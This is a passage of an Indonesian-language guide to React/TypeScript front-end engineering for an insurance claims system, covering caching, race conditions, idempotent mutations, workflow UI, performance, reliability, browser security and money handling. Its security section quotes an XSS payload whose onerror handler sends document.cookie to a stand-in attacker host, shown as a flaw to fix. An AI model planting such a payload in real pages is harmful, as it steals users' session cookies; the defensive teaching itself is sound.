function DeclineDialog({ claim }: Props) {
  const form = useForm<DeclineForm>({ resolver: zodResolver(declineSchema) });  // form state
  ...
}
```

**Pertanyaan penentu** saat ragu: *siapa pemilik kebenarannya?* Server → cache query. User ingin bisa membagikan atau refresh → URL. Sedang diisi → form. Hanya satu komponen yang peduli → lokal.

**Pegangan:** jangan menyalin data server ke store. Satu data, satu sumber kebenaran, satu tempat.

## 9. Server state: cache, query key, dan invalidation

**Intuisi.** Data dari server adalah **foto** papan pengumuman, bukan papannya. Foto berguna supaya kamu tidak bolak-balik ke papan, tetapi perlu aturan: foto ini milik papan yang mana (**key**), berapa lama dianggap masih akurat (**staleTime**), dan kapan harus dibuang karena kamu sendiri baru saja mengubah papannya (**invalidation**).

**Tiga konsep yang sering tertukar**

|  | Memoization | Caching | Invalidation |
| --- | --- | --- | --- |
| Menyimpan | Hasil fungsi murni | Data dari sumber lambat (API) | — |
| Bisa usang? | Tidak, selama input sama | Ya, sumbernya bisa berubah | Menentukan kapan cache tidak dipercaya |
| Contoh | `useMemo`, `React.memo` | Cache query di data layer, HTTP cache | `invalidate(['claims'])` setelah decline |
| Analogi Spring | — | `@Cacheable` | `@CacheEvict` |

### Before: setiap komponen mengambil sendiri

```tsx
function ClaimHeader({ id }: { id: string }) {
  const [claim, setClaim] = useState<ClaimDetail>();
  useEffect(() => { api.claims.get(id).then(setClaim); }, [id]);
  ...
}
function ClaimActions({ id }: { id: string }) {
  const [claim, setClaim] = useState<ClaimDetail>();
  useEffect(() => { api.claims.get(id).then(setClaim); }, [id]);   // request yang sama, lagi
  ...
}
```

**Kenapa bermasalah:** satu halaman mengirim request yang sama berkali-kali; tiap komponen bisa menampilkan versi data berbeda; kode loading/error ditulis ulang di mana-mana; dan setelah aksi, tidak ada cara terpusat untuk memberi tahu "data ini sudah berubah".

### After: satu cache, satu definisi query

```ts
// features/claims/queries.ts — query factory: satu tempat untuk key dan cara mengambil
export const claimQueries = {
  all: ['claims'] as const,
  register: (f: RegisterFilter) => ({
    key: [...claimQueries.all, 'register', f] as const,
    fn: (signal: AbortSignal) => api.claims.register(f, signal),
    staleTime: 15_000,
  }),
  detail: (id: string) => ({
    key: [...claimQueries.all, 'detail', id] as const,
    fn: (signal: AbortSignal) => api.claims.get(id, signal),
    staleTime: 5_000,
  }),
};

// Komponen mana pun:
const claim = useQuery(claimQueries.detail(id));   // request dikirim sekali, dibagi bersama
```

Inti mekanisme cache buatan sendiri (versi sangat ringkas):

```ts
// Kontrak data layer — dipakai dengan bentuk yang SAMA di seluruh modul
//   useQuery(query)                         query = { key, fn, staleTime?, enabled? }
//   useMutation({ mutationFn, onSuccess?, onError? })
//   setQueryData(key, data)   ·   invalidate(prefixKey)

type Key = readonly unknown[];
type Entry = {
  key: Key; data?: unknown; error?: unknown; updatedAt: number;
  inflight?: Promise<unknown>; controller?: AbortController;
  subscribers: number; listeners: Set<() => void>;
};
const cache = new Map<string, Entry>();
const hash = (key: Key) => JSON.stringify(key);
const notify = (e: Entry) => e.listeners.forEach(l => l());

function entryFor(key: Key): Entry {
  let e = cache.get(hash(key));
  if (!e) { e = { key, updatedAt: 0, subscribers: 0, listeners: new Set() }; cache.set(hash(key), e); }
  return e;
}

// Prefix dibandingkan PER ELEMEN, bukan sebagai string:
// ['claims','detail','1'] tidak boleh mengenai ['claims','detail','10']
function isPrefix(prefix: Key, key: Key) {
  return prefix.length <= key.length && prefix.every((p, i) => hash([p]) === hash([key[i]]));
}

export function fetchQuery<T>(q: Query<T>): Promise<T> {
  const e = entryFor(q.key);
  const fresh = Date.now() - e.updatedAt < (q.staleTime ?? 0);
  if (fresh && e.data !== undefined) return Promise.resolve(e.data as T);   // pakai foto
  if (e.inflight) return e.inflight as Promise<T>;                           // deduplikasi
  const controller = (e.controller = new AbortController());
  e.inflight = q.fn(controller.signal)
    .then(d => { e.data = d; e.error = undefined; e.updatedAt = Date.now(); return d; })
    .catch(err => { if (!controller.signal.aborted) e.error = err; throw err; })
    .finally(() => { e.inflight = undefined; e.controller = undefined; notify(e); });
  return e.inflight as Promise<T>;
}

// useQuery memanggil ini saat komponen mulai/berhenti memakai sebuah key
export function subscribe(key: Key, listener: () => void) {
  const e = entryFor(key);
  e.subscribers++; e.listeners.add(listener);
  return () => {
    e.subscribers--; e.listeners.delete(listener);
    if (e.subscribers === 0) e.controller?.abort();   // batalkan HANYA jika tak ada lagi yang menunggu
  };
}

export function setQueryData(key: Key, data: unknown) {
  const e = entryFor(key);
  e.data = data; e.updatedAt = Date.now(); notify(e);
}

export function invalidate(prefix: Key) {
  for (const e of cache.values()) if (isPrefix(prefix, e.key)) { e.updatedAt = 0; notify(e); }
}
```

Dua keputusan desain penting di kode di atas: **(1)** `invalidate` membandingkan key per elemen, sehingga `['claims','detail','1']` tidak ikut menghapus cache klaim `'10'` atau `'123'`, dan `['claims']` tidak mengenai `['claimsArchive']`; **(2)** request hanya dibatalkan saat **tidak ada lagi komponen yang memakainya**. Kalau setiap komponen membatalkan sendiri, deduplikasi dan pembatalan saling bertabrakan: satu komponen yang unmount akan menggagalkan request milik komponen lain. Saat key sebuah komponen berubah (misalnya filter diganti), ia berhenti berlangganan key lama, dan request lama dibatalkan bila tidak ada pemakai lain. Itulah yang mencegah race condition di bagian 10.

Versi produksi masih perlu retry, refetch saat tab aktif kembali, dan pembersihan entry yang lama tidak dipakai. Objek di dalam key (misalnya filter) juga harus dibentuk dengan urutan properti yang konsisten, karena perbandingannya memakai JSON. Semua ini persis yang disediakan TanStack Query; membuatnya sendiri sekali membuat kamu paham kenapa library itu ada.

**Aturan mindset**

- **Key memuat semua parameter** yang memengaruhi hasil: filter, halaman, ID, bahkan user/tenant bila relevan. Key tidak lengkap = data yang salah ditampilkan.
- **Key hierarkis** (`['claims']` → `['claims','register',f]` → `['claims','detail',id]`) supaya satu `invalidate(['claims'])` menyegarkan semua yang terkait.
- **staleTime sesuai sifat data:** master data (daftar decline reason) menit hingga jam; data transaksi (status klaim) detik.
- **Bedakan `pending` dan `fetching`:** spinner penuh hanya saat belum ada data sama sekali; saat refresh di background, tampilkan data lama.
- **Setelah mutasi, tanyakan "data mana yang ikut berubah?"** dan invalidate semuanya (detail, register, My Work, badge counter).
- **Jangan menyalin data cache ke `useState`/store.** Hitung data turunan langsung dari hasil query.

**"Kalau antar halaman hanya mengirim ID, apa tidak boros request?"** Tidak, justru di sinilah cache bekerja. Response mutasi mengisi cache, dan data dari list dipakai sebagai tampilan awal detail. Perpindahan halaman sering tidak mengirim request sama sekali, tetapi data tetap bisa disegarkan dari server.

**Pegangan:** server adalah sumber kebenaran, key adalah identitas data, cache boleh usang sebentar, dan setiap mutasi menjawab "cache mana yang harus di-invalidate?"

## 10. Race condition, lifecycle, dan memory leak

**Intuisi.** Kamu memesan ojek online, lalu membatalkan dan memesan ulang ke alamat lain. Kalau aplikasi tidak membatalkan pesanan pertama, dua ojek datang, dan yang tiba terakhir yang kamu naiki, padahal itu yang salah alamat. Request jaringan sama: yang dikirim lebih dulu belum tentu kembali lebih dulu.

### Before: pencarian polis yang menampilkan hasil salah

```tsx
function PolicySearch() {
  const [q, setQ] = useState('');
  const [results, setResults] = useState<PolicyRow[]>([]);

  useEffect(() => {
    fetch(`/api/policies?q=${q}`).then(r => r.json()).then(setResults);
  }, [q]);

  return <input value={q} onChange={e => setQ(e.target.value)} />;
}
```

**Kenapa bermasalah**

- Mengetik "B-1234" mengirim **6 request** (satu per huruf), membebani server.
- Request "B-1" yang lambat bisa kembali **setelah** "B-1234" dan menimpa hasilnya. Kotak pencarian berisi "B-1234", daftar berisi hasil "B-1".
- Nilai `q` tidak di-encode, jadi karakter seperti `&` merusak query string.

### After

```tsx
function PolicySearch() {
  const [q, setQ] = useState('');
  const debouncedQ = useDebouncedValue(q, 350);                 // tunggu user berhenti mengetik
  const search = useQuery({
    key: ['policies', 'search', debouncedQ],
    fn: signal => api.policies.search(debouncedQ, signal),     // AbortController di dalam
    enabled: debouncedQ.trim().length >= 3,
  });
  ...
}

// api client
export function search(q: string, signal: AbortSignal) {
  const params = new URLSearchParams({ q });                    // encoding yang benar
  return http.get<PolicyRow[]>(`/api/policies?${params}`, { signal });
}
```

Saat key berubah, request lama dibatalkan, sehingga response usang tidak pernah sampai ke layar. Debounce mengurangi request dari 6 menjadi 1.

### Before: memory leak di halaman yang dibuka seharian

```tsx
useEffect(() => {
  window.addEventListener('resize', recalcColumns);
  const socket = openClaimEvents(claimId);
  socket.onmessage = e => setEvents(prev => [...prev, JSON.parse(e.data)]);
}, [claimId]);   // tanpa cleanup
```

**Kenapa bermasalah:** setiap kali user berpindah klaim, listener dan koneksi baru ditambahkan tanpa yang lama dilepas. Setelah membuka 50 klaim, ada 50 koneksi aktif dan 50 listener `resize`. Aplikasi back-office sering dibiarkan terbuka 8 jam, sehingga browser makin berat dan event muncul di klaim yang salah.

### After

```tsx
useEffect(() => {
  window.addEventListener('resize', recalcColumns);
  const socket = openClaimEvents(claimId);
  socket.onmessage = e => setEvents(prev => [...prev, JSON.parse(e.data)]);
  return () => {                                   // cleanup: lepaskan semua yang dipasang
    window.removeEventListener('resize', recalcColumns);
    socket.close();
  };
}, [claimId]);
```

**Daftar yang wajib dibersihkan:** event listener, `setInterval`/`setTimeout`, WebSocket/SSE, subscription store, `AbortController` untuk request yang masih berjalan.

Cara memeriksa: Chrome DevTools → Memory → ambil heap snapshot, buka-tutup halaman 20 kali, ambil snapshot lagi, dan bandingkan jumlah listener serta objek yang tertahan.

**Pegangan:** setiap yang dipasang di effect harus dilepas di cleanup, dan setiap request harus bisa dibatalkan saat tidak lagi relevan.

## 11. Mutasi aman: double submit, idempotensi, dan konflik versi

**Intuisi.** Di mesin ATM, menekan tombol "Tarik" dua kali karena layar lambat tidak boleh mengeluarkan uang dua kali. Dan jika dua orang memegang kartu untuk rekening yang sama, bank harus tahu siapa yang bertransaksi lebih dulu. Setiap aksi yang mengubah data harus aman diulang dan aman dilakukan bersamaan.

### Before

```tsx
function GrantAuthorityButton({ claim }: { claim: ClaimDetail }) {
  const grant = async () => {
    await fetch(`/api/claims/${claim.id}/grant`, { method: 'POST' });
    claim.status = 'SETTLEMENT_APPROVED';    // mutasi lokal, tebakan status
    refreshList();
  };
  return <button onClick={grant}>Grant authority</button>;
}
```

**Kenapa bermasalah**

| Skenario | Akibat |
| --- | --- |
| Jaringan lambat, user klik 3 kali | 3 request; bisa tercatat 3 keputusan, notifikasi terkirim 3 kali |
| Supervisor lain baru saja men-decline klaim ini | Keputusan saling timpa; status akhir tergantung siapa yang terakhir |
| Server menolak (403, 409, 500) | Error diabaikan, UI tetap menampilkan status hasil tebakan |
| Klaim di atas limit butuh Manager | Status sebenarnya `PENDING_AUTHORITY`, bukan `SETTLEMENT_APPROVED`; tebakan salah |

### After

```tsx
export function useClaimAction(claim: ClaimDetail, action: ClaimAction) {
  // Satu Idempotency-Key per NIAT aksi: dibuat sekali, dipakai ulang di setiap retry,
  // dan baru diganti setelah aksi berhasil. Jika response pertama hilang lalu user menekan
  // "coba lagi", key-nya SAMA → backend mengembalikan hasil pertama, bukan transaksi kedua.
  const idempotencyKey = useRef(crypto.randomUUID());

  return useMutation({
    mutationFn: (payload?: unknown) =>
      api.claims.perform(claim.id, action, payload, {
        ifMatch: claim.version,                        // optimistic locking
        idempotencyKey: idempotencyKey.current,
      }),
    onSuccess: updated => {
      idempotencyKey.current = crypto.randomUUID();   // niat berikutnya = key baru
      setQueryData(claimQueries.detail(claim.id).key, updated);   // status dari SERVER, bukan tebakan
      invalidate(claimQueries.all);
      invalidate(['my-work']);
    },
  });
}

function GrantAuthorityButton({ claim }: { claim: ClaimDetail }) {
  const grant = useClaimAction(claim, 'GRANT_AUTHORITY');
  if (grant.error?.status === 409) return <ConflictBanner onReload={() => invalidate(claimQueries.detail(claim.id).key)} />;
  return (
    <Button disabled={grant.isPending} onClick={() => grant.mutate()}>
      {grant.isPending ? 'Memproses…' : 'Grant authority'}
    </Button>
  );
}
```

**Tiga lapis perlindungan**

1. **Tombol nonaktif selama proses** mencegah klik ganda biasa. Ini hanya kenyamanan, bukan jaminan.
2. **`Idempotency-Key`** membuat backend mengenali request yang diulang (retry otomatis, refresh, dua tab) dan mengembalikan hasil pertama, tanpa membuat transaksi baru.
3. **`If-Match: <version>`** membuat backend menolak dengan `409 Conflict` bila klaim sudah diubah orang lain. UI menampilkan siapa yang mengubah dan mengajak memuat ulang.

**Kesalahan yang sering terjadi:** membuat `crypto.randomUUID()` di dalam fungsi yang mengirim request. Setiap percobaan ulang lalu mendapat key baru, sehingga backend menganggapnya transaksi baru, dan perlindungan idempotensi hilang tepat di situasi yang membutuhkannya. Key harus hidup selama niat aksinya hidup (misalnya selama dialog terbuka). Jika user mengubah isian lalu mengirim ulang dengan key yang sama, backend sebaiknya menolak dengan `422` karena payload berbeda untuk key yang sama.

**Optimistic update** (mengubah tampilan sebelum server menjawab) hanya dipakai untuk aksi berisiko rendah yang hampir pasti berhasil, misalnya menandai notifikasi sudah dibaca. Untuk aksi workflow dan uang, tunggu jawaban server, dan selalu siapkan rollback bila memakai optimistic update.

**Pegangan:** setiap aksi harus aman diklik dua kali dan aman dilakukan bersamaan. Status setelah aksi selalu diambil dari jawaban server, bukan ditebak.

## 12. Form dan alur antar form: serahkan ID, bukan salinan

**Intuisi.** Saat memindahkan pasien dari IGD ke rawat inap, perawat menyerahkan **nomor rekam medis**, bukan fotokopi catatan yang dibuat tadi pagi. Bagian rawat inap membuka rekam medis terbaru sendiri, sehingga hasil lab yang baru masuk tidak terlewat. Antar form sama: yang diserahkan adalah identitas dan status, datanya diambil dari sumber terbaru.

### Before: data diserahkan lewat memori

```tsx
// Langkah adjustment → halaman authority
navigate('/authority', { state: { claim, settlementAmount: 7_500_000 } });

// AuthorityPage.tsx
const { claim, settlementAmount } = useLocation().state;   // undefined setelah refresh
```

**Kenapa bermasalah**

- Refresh, buka di tab baru, atau datang dari link email → halaman kosong atau crash.
- `settlementAmount` adalah salinan. Jika adjuster lain mengubah adjustment, approver menyetujui angka lama.
- Nilai dari front end bisa dimanipulasi; server tidak boleh mempercayainya.

### After: URL membawa ID, halaman mengambil data sendiri

```tsx
navigate(`/claims/${claim.id}/authority`, { replace: true });

// AuthorityPage.tsx
const { claimId } = useParams();
const claim = useQuery(claimQueries.detail(claimId!));   // sering langsung dari cache, tetap bisa refresh
```

Nilai kritis (settlement amount, status, limit) **dihitung dan divalidasi ulang di backend** saat aksi dikirim. `replace: true` mencegah tombol Back membawa user kembali ke form yang sudah disubmit.

### Before: wizard yang kehilangan data

```tsx
const [step, setStep] = useState(1);
const [fnol, setFnol] = useState<FnolDraft>({});   // hilang saat refresh, token habis, atau Back
```

### After: draft di server, step di URL

```tsx
// /fnol/:draftId?step=3
const { draftId } = useParams();
const [params, setParams] = useSearchParams();
const step = Number(params.get('step') ?? 1);
const draft = useQuery(fnolQueries.draft(draftId!));
const saveStep = useMutation({ mutationFn: api.fnol.saveStep });   // disimpan setiap pindah step

useBeforeUnloadWhen(form.formState.isDirty);   // peringatan bila ada isian belum tersimpan
```

### Before: error validasi yang tidak membantu

```tsx
try { await api.fnol.submit(draftId); }
catch { toast.error('Terjadi kesalahan'); }
```

### After: error per field dari Problem Details

```tsx
const submit = useMutation({
  mutationFn: api.fnol.submit,
  onError: (err: ApiError) => {
    if (err.status === 422) err.problem.errors.forEach(e => form.setError(e.field, { message: e.message }));
    // contoh: { field: 'dateOfLoss', message: 'Tanggal kejadian di luar periode polis' }
  },
});
```

**Prinsip form yang baik**

- Validasi di front end (Zod) untuk umpan balik cepat; validasi di backend untuk kebenaran.
- Error ditampilkan **di samping field** yang salah, dengan pesan yang menjelaskan cara memperbaiki.
- Validasi lintas form (misalnya tanggal kejadian harus dalam periode polis) wajib di backend; front end memetakan error itu ke field yang relevan, termasuk di step sebelumnya.
- Data sensitif (NIK, nomor rekening) tidak pernah dibawa lewat query string atau localStorage.

**Pegangan:** antar form cukup serahkan ID lewat URL. Setiap halaman mengambil data terbarunya sendiri, dan pekerjaan user tidak boleh hilang.

## 13. Workflow di front end: tampilkan, jangan putuskan

**Intuisi.** Pelayan restoran tidak memutuskan menu apa yang tersedia; ia membaca papan dari dapur. Saat dapur kehabisan bahan, papan diganti dan pelayan otomatis menawarkan yang benar. Dalam workflow, backend adalah dapur (pemilik aturan), front end adalah pelayan (menampilkan dan memandu).

### Before: aturan workflow diduplikasi di front end, status dengan boolean

```tsx
type Claim = { isSubmitted: boolean; isApproved: boolean; isDeclined: boolean; amount: number };
// isApproved && isDeclined bisa sama-sama true: state mustahil yang tetap mungkin

{user.role === 'SUPERVISOR' && claim.isSubmitted && !claim.isApproved && claim.amount <= 50_000_000 && (
  <Button onClick={approve}>Approve</Button>
)}
```

**Kenapa bermasalah:** limit Rp50 juta ditulis di front end dan backend. Saat admin mengubah limit, keduanya tidak sinkron: tombol tampil tapi aksi ditolak, atau aksi sah tidak bisa dilakukan.

### After: status sebagai union, aksi dari server

```ts
// Tipe dari OpenAPI — status dan aksi sama persis dengan enum backend
type ClaimStatus = 'FNOL_DRAFT' | 'COVERAGE_VERIFICATION' | 'PENDING_AUTHORITY' | 'SETTLED' | 'DECLINED' /* ... */;
type ClaimAction = 'GRANT_AUTHORITY' | 'REFER_BACK' | 'DECLINE' /* ... */;

interface ClaimDetail {
  id: string;
  status: ClaimStatus;
  version: number;
  allowedActions: ClaimAction[];   // dihitung server untuk user yang login
}
```

```tsx
const ACTION_UI: Record<ClaimAction, { label: string; dialog: ComponentType<{ claim: ClaimDetail }> }> = {
  GRANT_AUTHORITY: { label: 'Grant authority', dialog: GrantAuthorityDialog },
  REFER_BACK: { label: 'Refer back', dialog: ReferBackDialog },
  DECLINE: { label: 'Decline', dialog: DeclineDialog },
  // TypeScript memaksa setiap aksi punya UI: aksi baru tanpa entri = error kompilasi
};

function ActionBar({ claim }: { claim: ClaimDetail }) {
  return claim.allowedActions.map(a => <ActionButton key={a} claim={claim} ui={ACTION_UI[a]} />);
}
```

Untuk state UI lokal yang rumit, model juga sebagai union, bukan beberapa boolean:

```ts
// Before: isLoading, isError, data — 8 kombinasi, sebagian mustahil
// After:
type Load<T> = { kind: 'pending' } | { kind: 'error'; error: ApiError } | { kind: 'success'; data: T };
```

### Proses panjang: before vs after

**Before:** tombol "Approve payment" menunggu request HTTP yang memanggil bank selama 40 detik. Request timeout, user refresh dan klik lagi, transfer berjalan dua kali.

**After:** backend langsung membalas `202 Accepted` dengan `jobId`. Front end menampilkan status job (antre, berjalan, berhasil, gagal) dengan polling bertahap atau SSE; status tetap terlihat setelah refresh karena tersimpan di server, dan tombol tidak bisa memulai job ganda.

### Hal yang wajib ada di layar workflow

- **Posisi saat ini:** status, siapa yang memegang klaim, sudah berapa lama.
- **Timeline:** siapa melakukan apa, kapan, dan catatannya (dari audit log backend).
- **Aksi yang tersedia** hanya dari `allowedActions`; aksi kritis lewat dialog dengan konfirmasi dan alasan wajib.
- **Deep link aman:** approver membuka link dari email untuk klaim yang sudah diputus orang lain melihat pesan jelas ("Sudah di-decline oleh A pada 10.04"), bukan tombol yang masih aktif.

**Pegangan:** backend memiliki aturan workflow; front end menampilkan status, memandu aksi yang diizinkan, dan selalu menganggap status di layar bisa usang.

## 14. Performa: kirim lebih sedikit, gambar lebih sedikit, hitung lebih pintar

**Intuisi.** Restoran lambat biasanya bukan karena kokinya lambat, tetapi karena bahan yang dipesan terlalu banyak (bundle besar), semua meja dilayani sekaligus walau sebagian kosong (merender semua baris), atau koki mencari bumbu dengan membuka setiap laci satu per satu (algoritma O(n²)).

### Before: lookup di dalam loop (O(n²))

```ts
// 5.000 klaim × 5.000 assessor = 25 juta perbandingan
const rows = claims.map(c => ({
  ...c,
  assessorName: assessors.find(a => a.id === c.assessorId)?.name,
}));
```

### After: Map untuk lookup O(1)

```ts
const assessorById = new Map(assessors.map(a => [a.id, a]));        // dibangun sekali: O(n)
const rows = claims.map(c => ({ ...c, assessorName: assessorById.get(c.assessorId)?.name }));
// ~10.000 operasi, bukan 25 juta
```

Sama untuk pengecekan keanggotaan: `selectedIds.includes(id)` di dalam loop → ganti dengan `new Set(selectedIds).has(id)`.

### Before: merender 5.000 baris

```tsx
<tbody>{claims.map(c => <ClaimRow key={c.id} claim={c} />)}</tbody>
```

**Kenapa bermasalah:** 5.000 baris × 10 kolom = 50.000 elemen DOM. Scroll patah-patah, memori tinggi, dan setiap perubahan kecil memicu kerja besar. Lagi pula, mengirim 5.000 baris ke browser berarti payload besar dan query berat di server.

### After: pagination di server + virtualisasi

```tsx
// 1. Server hanya mengirim satu halaman (misalnya 50 baris) sesuai filter & sort di URL
const page = useQuery(claimQueries.register({ ...filter, page: n, size: 50 }));

// 2. Untuk halaman panjang, hanya baris yang terlihat yang dirender
<VirtualRows count={rows.length} rowHeight={40} overscan={8}>
  {index => <ClaimRow key={rows[index].id} claim={rows[index]} />}
</VirtualRows>
```

### Before: bundle satu file besar

Semua halaman, termasuk admin dan chart yang jarang dibuka, dimuat saat login. Di jaringan kantor lewat VPN, layar pertama baru muncul setelah beberapa detik.

### After: lazy load per route

```tsx
const AuthorityLimitsPage = lazy(() => import('./features/admin/AuthorityLimitsPage'));

<Route path="/admin/authority-limits" element={
  <Suspense fallback={<PageSkeleton />}><AuthorityLimitsPage /></Suspense>
} />
```

Periksa ukuran bundle dengan bundle analyzer, dan ganti library berat bila ada alternatif ringan (misalnya `moment` → `date-fns`).

### Before vs after: pencarian

Setiap ketukan keyboard mengirim request (lihat bagian 10). **After:** debounce 300–500 ms dan minimal 3 karakter.

**Urutan kerja performa**

1. Ukur di kondisi nyata: Chrome DevTools (Performance, Network throttling), React Profiler, Core Web Vitals (LCP, INP, CLS).
2. Perbaiki yang terbesar dulu: biasanya jumlah data dan jumlah request, bukan micro-optimization.
3. Baru setelah itu memoization (bagian 7).

**Pegangan:** kirim data seperlunya, render yang terlihat saja, cari dengan Map/Set, dan selalu ukur sebelum mengoptimalkan.

## 15. Reliabilitas dan observability: rancang untuk kegagalan

**Intuisi.** Gedung yang baik tidak dirancang dengan asumsi "tidak akan ada kebakaran"; ia punya pintu darurat, sprinkler, dan alarm. Aplikasi yang baik tidak berasumsi jaringan selalu cepat, server selalu sehat, dan sesi tidak pernah habis.

### Before: hanya jalur sukses

```tsx
function MyWork() {
  const [items, setItems] = useState<WorkItem[]>([]);
  useEffect(() => { api.myWork().then(setItems); }, []);
  return <ul>{items.map(i => <WorkRow key={i.id} item={i} />)}</ul>;
}
```

**Kenapa bermasalah:** saat memuat, layar kosong (user mengira tidak ada tugas). Saat API gagal, layar tetap kosong tanpa penjelasan. "Tidak ada tugas" dan "gagal memuat" terlihat sama persis. Satu error render di satu baris membuat seluruh halaman blank putih.

### After: empat state, error boundary, pesan yang bisa ditindaklanjuti

```tsx
function MyWork() {
  const q = useQuery(myWorkQueries.list());
  if (q.status === 'pending') return <ListSkeleton rows={8} />;
  if (q.status === 'error')   return <ErrorState error={q.error} onRetry={q.refetch} />;
  if (q.data.length === 0)    return <EmptyState title="Tidak ada klaim yang menunggu Anda" />;
  return <WorkList items={q.data} isRefreshing={q.isFetching} />;
}

// Satu bagian gagal tidak menjatuhkan seluruh halaman
<ErrorBoundary fallback={<SectionError title="Timeline tidak dapat ditampilkan" />}>
  <ClaimTimeline claimId={id} />
</ErrorBoundary>
```

### Kebijakan retry

| Jenis error | Retry? | Alasan |
| --- | --- | --- |
| Jaringan putus, timeout, 502/503/504 | Ya, 2–3 kali dengan jeda bertambah | Sering sementara |
| 500 | Terbatas, untuk GET saja | Bisa bug, jangan membanjiri server |
| 400, 403, 404, 409, 422 | Tidak | Mengulang tidak mengubah hasil; tampilkan pesan |
| 401 (sesi habis) | Arahkan login ulang, **simpan isian form dulu** | Pekerjaan user tidak boleh hilang |
| POST/PUT aksi bisnis | Hanya dengan `Idempotency-Key` | Mencegah transaksi ganda |

### Before: deploy membuat user error

User membuka aplikasi pagi hari. Siang ada deploy baru; file chunk lama dihapus dari server. Saat user membuka halaman yang belum pernah dimuat, browser meminta chunk lama → `ChunkLoadError` → layar blank.

### After

Nama file berisi hash (otomatis di Vite), `index.html` tidak di-cache, server menyimpan chunk versi sebelumnya beberapa hari, dan aplikasi menangkap `ChunkLoadError` dengan menampilkan "Versi baru tersedia, muat ulang halaman".

### Observability: bisa melacak dari klik sampai log server

```ts
// http client: setiap request membawa correlation ID
headers.set('X-Request-Id', crypto.randomUUID());

// error yang tidak tertangani dikirim ke monitoring (misalnya Sentry) beserta request ID dan versi app
```

Saat user melapor "gagal grant authority jam 10.15", tim bisa mencari request ID yang sama di log Spring Boot dan menemukan penyebabnya dalam hitungan menit.

**Pegangan:** setiap layar punya tampilan untuk loading, error, kosong, dan sukses; retry hanya untuk yang aman; dan setiap error bisa dilacak sampai ke server.

## 16. Keamanan di browser: browser adalah wilayah yang tidak dipercaya

**Intuisi.** Semua yang dikirim ke browser sama dengan barang yang diserahkan ke tangan pengunjung: bisa dibuka, dibaca, dan diubah. Front end boleh membantu (menyembunyikan tombol, validasi cepat), tetapi **keamanan sesungguhnya selalu di server**.

### Before: menampilkan HTML dari user (XSS)

```tsx
// Kronologi kejadian diketik claimant lewat call center
<div dangerouslySetInnerHTML={{ __html: claim.circumstancesOfLoss }} />
// Isi: <img src=x onerror="fetch('https://evil.example/?c='+document.cookie)">
```

**Kenapa bermasalah:** skrip penyerang berjalan di browser setiap staf yang membuka klaim, dengan hak akses staf tersebut.

### After

```tsx
<p className="whitespace-pre-wrap">{claim.circumstancesOfLoss}</p>   // React meng-escape teks secara otomatis
```

Jika benar-benar butuh HTML (misalnya rich text), sanitasi dengan library seperti DOMPurify dan pasang **Content-Security-Policy** di server.

### Before: token di localStorage

```ts
localStorage.setItem('access_token', token);
fetch('/api/claims', { headers: { Authorization: `Bearer ${localStorage.getItem('access_token')}` } });
```

**Kenapa bermasalah:** satu celah XSS saja cukup untuk membaca semua isi localStorage dan mencuri token. Token bisa dipakai dari mana saja sampai kedaluwarsa.

### After: pola BFF (Backend for Frontend)

Spring Boot bertindak sebagai OAuth2 client ke Keycloak. Token disimpan di server; browser hanya memegang **session cookie** `HttpOnly` (tidak bisa dibaca JavaScript), `Secure`, dan `SameSite`. Karena memakai cookie, aktifkan **proteksi CSRF**: server mengirim token CSRF dan front end menyertakannya di header setiap request yang mengubah data.

```ts
// http client
const csrf = readCookie('XSRF-TOKEN');
fetch(url, { method: 'POST', credentials: 'same-origin', headers: { 'X-XSRF-TOKEN': csrf } });
```

**Catatan Spring Security 6:** cookie `XSRF-TOKEN` tidak otomatis bekerja dengan SPA. Backend perlu `CookieCsrfTokenRepository.withHttpOnlyFalse()` (agar JavaScript bisa membaca token) dan handler yang memastikan token di-*load* pada setiap response, karena Spring Security 6 menunda (*defer*) pembuatan token dan memakai format token ter-masking secara default. Lihat bagian "Single-Page Applications" di dokumentasi CSRF Spring Security. Tanpa konfigurasi ini, semua `POST` dari front end akan gagal dengan `403` tanpa pesan yang jelas.

### Before: menyembunyikan tombol dianggap keamanan

```tsx
{user.role === 'CLAIMS_MANAGER' && <Button onClick={grant}>Grant authority</Button>}
// Endpoint /grant tidak memeriksa role → siapa pun bisa memanggilnya lewat DevTools atau curl
```

### After

Server memeriksa role, limit authority, dan kepemilikan data (Motor Assessor hanya klaim yang ditugaskan) di **setiap** request. Front end menampilkan aksi dari `allowedActions` demi kenyamanan, bukan demi keamanan.

### CORS: bukan musuh, tapi juga bukan pelindung

CORS adalah aturan browser tentang **origin mana yang boleh membaca response**. Error CORS saat development biasanya diatasi dengan menyajikan front end dan API dari origin yang sama (proxy Vite ke Spring Boot), bukan dengan `Access-Control-Allow-Origin: *`. Ingat: CORS tidak mencegah orang memanggil API dengan curl, jadi otorisasi tetap wajib di server.

**Checklist singkat:** tidak ada `dangerouslySetInnerHTML` tanpa sanitasi; tidak ada token di localStorage; CSRF aktif untuk cookie; data sensitif tidak masuk URL atau log; error server tidak menampilkan stack trace ke user.

**Pegangan:** front end menyembunyikan untuk kenyamanan, server memeriksa untuk keamanan.

## 17. Angka, uang, ID, dan tanggal: matematika yang benar-benar terpakai

**Intuisi.** Komputer menyimpan angka desimal seperti kita menulis 1/3 sebagai 0,3333...: selalu ada sisa yang terpotong. Untuk kebanyakan hal itu tidak masalah, tetapi untuk uang, laporan keuangan, dan ID, sisa kecil itu menjadi bug yang mahal.

### Floating point

```ts
0.1 + 0.2                        // 0.30000000000000004
0.1 + 0.2 === 0.3                // false
Math.round(1.005 * 100) / 100    // 1, bukan 1.01 (1.005 * 100 = 100.49999999999999)
```

### Before: menghitung uang di browser

```tsx
const settlement = claim.repairEstimate - claim.betterment - claim.excess;   // number
<span>Rp {settlement.toFixed(2)}</span>
```

**Kenapa bermasalah:** hasil bisa berbeda satu rupiah dengan perhitungan backend (`BigDecimal`), sehingga approver melihat angka yang tidak sama dengan yang dibayar. Aturan bisnis (batas sum insured, tidak boleh negatif) juga terduplikasi di front end.

### After

```ts
// API mengirim uang sebagai string; front end hanya memformat
const idr = new Intl.NumberFormat('id-ID', { style: 'currency', currency: 'IDR', maximumFractionDigits: 0 });
export const formatIdr = (amount: string) => idr.format(Number(amount));   // "Rp 7.500.000"

// Pratinjau perhitungan? Tanya server.
const preview = useQuery(adjustmentQueries.preview(claimId, inputs));
```

`Number(amount)` di sini hanya untuk tampilan, dan aman karena nilai rupiah klaim jauh di bawah batas presisi. Jika suatu saat front end benar-benar harus menghitung desimal, gunakan library desimal (misalnya decimal.js), bukan `number`.

### Before: ID `Long` dari Java sebagai number

```ts
JSON.parse('{"id": 9007199254740993}').id   // 9007199254740992 — ID berubah diam-diam
```

